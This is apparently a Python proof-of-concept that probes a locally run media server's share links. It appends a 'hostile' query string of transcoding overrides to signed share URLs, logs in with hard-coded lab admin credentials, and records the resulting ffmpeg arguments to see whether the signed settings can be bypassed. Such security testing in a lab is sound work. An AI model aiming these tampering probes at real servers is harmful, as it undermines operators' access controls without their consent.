import json, subprocess, time, glob, shutil, uuid

B = "http://127.0.0.1:4533"; LOG = "/tmp/ffmpeg-argv.log"; DATA = "/tmp/ndlab/data"
def curl(a, t=40): return subprocess.run(["curl","-s","-m",str(t)]+a, capture_output=True).stdout
TOK = json.loads(curl(["-X","POST",B+"/auth/login","-H","Content-Type: application/json","-d",'{"username":"admin","password":"LabPass123!"}']))["token"]
def api(p,m="GET",b=None):
    a=["-X",m,B+p,"-H","x-nd-authorization: Bearer "+TOK]
    if b is not None: a+=["-H","Content-Type: application/json","-d",json.dumps(b)]
    return curl(a)
songs=json.loads(api("/api/song?_start=0&_end=20")); FLAC=[s for s in songs if s["suffix"]=="flac"][0]["id"]
def share(fmt,br):
    return json.loads(api("/api/share","POST",{"resourceIds":FLAC,"description":"x"+uuid.uuid4().hex[:5],"format":fmt,"maxBitRate":br}))["id"]
def tok(sid):
    m=curl([B+"/share/"+sid+"/m3u"]).decode()
    return [l.strip().rsplit("/",1)[-1] for l in m.splitlines() if "/share/s/" in l][0]
def flush():
    for p in glob.glob(DATA+"/cache*"): shutil.rmtree(p, ignore_errors=True)
    open(LOG,"w").close()
def show(label,url):
    flush()
    code=curl(["-o","/tmp/o.bin","-w","%{http_code} %{size_download}",url]).decode()
    time.sleep(0.9)
    raw=open(LOG,"rb").read().decode("utf-8","replace")
    print("### %s  HTTP %s" % (label, code))
    print("    argv: " + (raw.replace("\x00"," ").replace("\n"," ").strip() or "(none)"))

q="?format=mp3&maxBitRate=8&timeOffset=3&offset=3&bitrate=8&sampleRate=8000&channels=1"
t=share("flac",96)
show("share signed flac/96 + hostile query", B+"/share/s/"+tok(t)+q)
t=share("mp3",96)
show("share signed mp3/96 + hostile query", B+"/share/s/"+tok(t)+q)
t=share("mp3",0)
show("share signed mp3/default-br + hostile query", B+"/share/s/"+tok(t)+q)
print()
print("=== RAW LOG (od) ===")
print(subprocess.run(["sh","-c","od -c "+LOG],capture_output=True).stdout.decode())
